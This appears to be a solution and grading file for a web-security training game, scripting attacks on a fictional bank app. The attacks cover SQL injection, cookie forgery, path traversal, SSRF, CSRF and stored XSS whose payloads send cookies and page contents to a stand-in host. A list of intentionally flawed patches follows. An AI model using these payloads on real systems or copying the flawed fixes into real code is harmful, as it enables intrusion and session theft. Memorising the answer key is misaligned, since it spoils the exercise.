// How to win each job, the bonus included, and patches that look right but are not.
const hint = (job, n = 3) => job.hints[n];
const SOLVE = {
  '01': async (p) => { await p.you.request('/staff/board'); },
  '02': async (p) => { await p.you.get('/statement?account=1004'); await p.you.get('/statement?account=1'); },
  '03': async (p) => { await p.you.post('/buy', 'product=3&price=1&quantity=1'); await p.you.post('/buy', 'product=1&price=600&quantity=-5'); await p.you.get('/'); },
  '04': async (p) => { await p.you.post('/signin', { username: "pinch' --", password: 'x' }); await p.you.post('/signin', { username: "o''hara' --", password: 'x' }); },
  '05': async (p) => {
    p.you.setCookie('pass', 'eyJuYW1lIjoicm9va2llIiwicm9sZSI6Im1hbmFnZXIifQ=='); await p.you.get('/office');
    p.you.setCookie('pass', btoa('{"name":"x","role":"pelican"}')); await p.you.get('/office');
  },
  '06': async (p) => { await p.you.post('/lockers/open', { number: 118, pin: '1987' }); },
  '07': async (p) => { for (const q of ["' UNION SELECT name, sql, 1 FROM sqlite_master --", "' UNION SELECT door, code, 1 FROM archive_keys --", "' OR 1=1 --"]) await p.you.get('/?q=' + encodeURIComponent(q)); },
  '08': async (p) => {
    await p.you.post('/suggest', { name: 'x', text: "<script>fetch('https://crew.example/?c=' + encodeURIComponent(document.cookie))</script>" });
    await openHidden(p.pinch, BANK + '/');
    const c = /session=(\w+)/.exec(dropText(p.world.drops));
    p.you.setCookie('session', c?.[1] ?? ''); await p.you.get('/diary');
    await p.you.post('/suggest', { name: 'x', text: "<img src=x onerror=\"fetch('/diary').then(r=>r.text()).then(t=>{document.location='https://crew.example/?d='+encodeURIComponent(t)})\">" });
    await openHidden(p.pinch, BANK + '/');
  },
  '09': async (p) => { for (const f of ['....//private/index.txt', '....//private/baths-lane.txt', '....//app/server.js']) await p.you.get('/open?file=' + f); },
  '10': async (p) => {
    p.world.pages['/prize'] = hint(p.job).split('\n\n')[1]; await openHidden(p.pinch, CREW + '/prize', {}, 600);
    p.world.pages['/prize'] = "<script>fetch('https://pelican.example/boxes/release', {method:'POST',credentials:'include',body:new URLSearchParams({box:12,to:'rookie'})})</script>"; await openHidden(p.pinch, CREW + '/prize', {}, 600);
  },
  '11': async (p) => { for (const s of ['http://10.0.0.7/', 'http://VAULT.internal/contents', 'http://167772167/']) await p.you.get('/rates?source=' + encodeURIComponent(s)); },
  '12': async (p) => {
    const [one, two] = hint(p.job).split('\n\n');
    const r = await p.you.get('/services?q=' + encodeURIComponent(one.replace('1. Search:  ', '')));
    if (!r.res.includes(PASSWORDS.tarquin)) throw new Error('no password');
    await p.you.post('/signin', { username: 'tarquin', password: PASSWORDS.tarquin });
    await p.you.post('/messages', { text: two.split('\n')[1] + ' goodbye' });
    await openHidden(p.pinch, BANK + '/desk', {}, 600);
    await p.you.post('/vault', { phrase: 'herring at dawn', pin: '741' });
  },
};
// These run in the page itself, exactly as the last hint words them.
const CONSOLE = { '06': (job) => hint(job).split('\n\n')[1], '12': (job) => hint(job).split('In the Console:\n')[1] };

const rep = (a, b, all) => (s) => { if (!s.includes(a)) throw new Error('nothing to replace: ' + a); return all ? s.replaceAll(a, b) : s.replace(a, b); };
const both = (...f) => (s) => f.reduce((x, g) => g(x), s);
// [job, what someone might try, change to the original code, who must complain]
const NAIVE = [
  ['01', 'server check but password still in the page', rep("app.all('/staff/board', (req, res) => {", "app.all('/staff/board', (req, res) => {\nif (req.body.password !== STAFF_PASSWORD) return res.status(403).text('no');"), ['jackdaw']],
  ['02', 'compares with accounts.owner', rep('  const lines', "  if (account.owner !== user.username) return res.status(403).text('no');\n  const lines"), ['ines']],
  ['03', 'price from the database, offer forgotten', rep('Number(req.body.price) * quantity', 'product.price * quantity'), ['ines', 'jackdaw', 'shrike']],
  ['03', 'price fixed, quantity not', rep('Number(req.body.price) * quantity', '(product.offer ?? product.price) * quantity'), ['jackdaw', 'shrike']],
  ['03', 'negative check only', both(rep('Number(req.body.price) * quantity', '(product.offer ?? product.price) * quantity'), rep('  if (total >', "  if (quantity < 0) return res.status(400).text('no');\n  if (total >")), ['shrike']],
  ['04', 'bans apostrophes', rep("  const user = db.get(`", "  if (username.includes(\"'\")) return res.status(400).text('no');\n  const user = db.get(`"), ['ohara']],
  ['04', 'doubles only the first apostrophe', rep("'${username}'", "'${username.replace(\"'\", \"''\")}'"), ['shrike']],
  ['05', 'looks up the role by the name in the cookie', rep('  return JSON.parse(atob(req.cookies.pass));', "  try { const p = JSON.parse(atob(req.cookies.pass)); const u = db.get('SELECT * FROM users WHERE username = ?', [p.name]); return u && { name: u.username, role: u.role }; } catch { return null; }"), ['jackdaw', 'shrike']],
  ['06', 'counts by address', both(rep("app.get('/', ", "const tries = {};\napp.get('/', "), rep("  if (req.body.pin !==", "  if ((tries[req.ip] ?? 0) > 4) return res.status(429).text('no');\n  if (req.body.pin !== locker.pin) tries[req.ip] = (tries[req.ip] ?? 0) + 1;\n  if (req.body.pin !==")), ['wendell', 'jackdaw']],
  ['06', 'counts by what was typed, never resets', both(rep("app.get('/', ", "const tries = {};\napp.get('/', "), rep("  if (req.body.pin !==", "  const n = req.body.number;\n  if ((tries[n] ?? 0) > 4) return res.status(429).text('no');\n  if (req.body.pin !== locker.pin) tries[n] = (tries[n] ?? 0) + 1;\n  if (req.body.pin !==")), ['wendell', 'shrike']],
  ['06', 'one count for the whole bank', both(rep("app.get('/', ", "let tries = 0;\napp.get('/', "), rep("  if (req.body.pin !==", "  if (tries > 4) return res.status(429).text('no');\n  if (req.body.pin !== locker.pin) tries++; else tries = 0;\n  if (req.body.pin !==")), ['dot']],
  ['07', 'bans the word union', rep("  const found", "  if (/union|select/i.test(q)) return res.status(400).text('no');\n  const found"), ['wendell', 'ohara', 'jackdaw']],
  ['08', 'strips script tags', rep("VALUES (?, ?)', [name.trim() || 'Anonymous', text]", "VALUES (?, ?)', [name.trim() || 'Anonymous', text.replace(/<\\/?script[^>]*>/gi, '')]"), ['dennis', 'jackdaw', 'shrike']],
  ['08', 'HttpOnly cookie only', rep('sessions.create(user.username));', 'sessions.create(user.username), { httpOnly: true });'), ['dennis', 'magpie', 'jackdaw', 'shrike']],
  ['08', 'escapes on saving and on showing', both(rep('<p>${s.text}</p>', '<p>${esc(s.text)}</p>'), rep('${s.name}', '${esc(s.name)}', true), rep("'Anonymous', text]", "'Anonymous', esc(text)]")), ['wendell', 'ohara', 'dennis']],
  ['09', 'blocks any ..', rep("  const text", "  if ((req.query.file ?? '').includes('..')) return res.status(400).text('no');\n  const text"), ['wendell', 'dot']],
  ['09', 'startsWith without the last slash', both(rep(".replaceAll('../', '')", ''), rep("  const text = files.read('/bank/public/' + name);", "  const full = path.resolve('/bank/public', name);\n  if (!full.startsWith('/bank/public') || !files.exists(full)) return res.status(404).text('no');\n  const text = files.read(full);")), ['shrike']],
  ['10', 'SameSite Strict', both(rep("sameSite: 'None'", "sameSite: 'Strict'"), rep("app.all(", "app.post(")), ['ines']],
  ['10', 'SameSite Lax but links still work', rep("sameSite: 'None'", "sameSite: 'Lax'"), ['jackdaw']],
  ['10', 'token compared when neither exists', both(rep("app.all(", "app.post("), rep("  const { box, to }", "  if (String(req.body.token) !== String(currentSession(req).token)) return res.status(403).text('no');\n  const { box, to }")), ['magpie', 'shrike']],
  ['11', 'lower-cases the filter', rep("source.includes('vault.internal')", "/vault\\.internal|10\\.0\\.0\\.7/i.test(source)"), ['dennis', 'magpie', 'shrike']],
  ['11', 'must contain a partner name', rep("source.includes('vault.internal')", "!/rates\\.example|fx\\.harbour\\.example/i.test(source)"), ['jackdaw', 'shrike']],
];
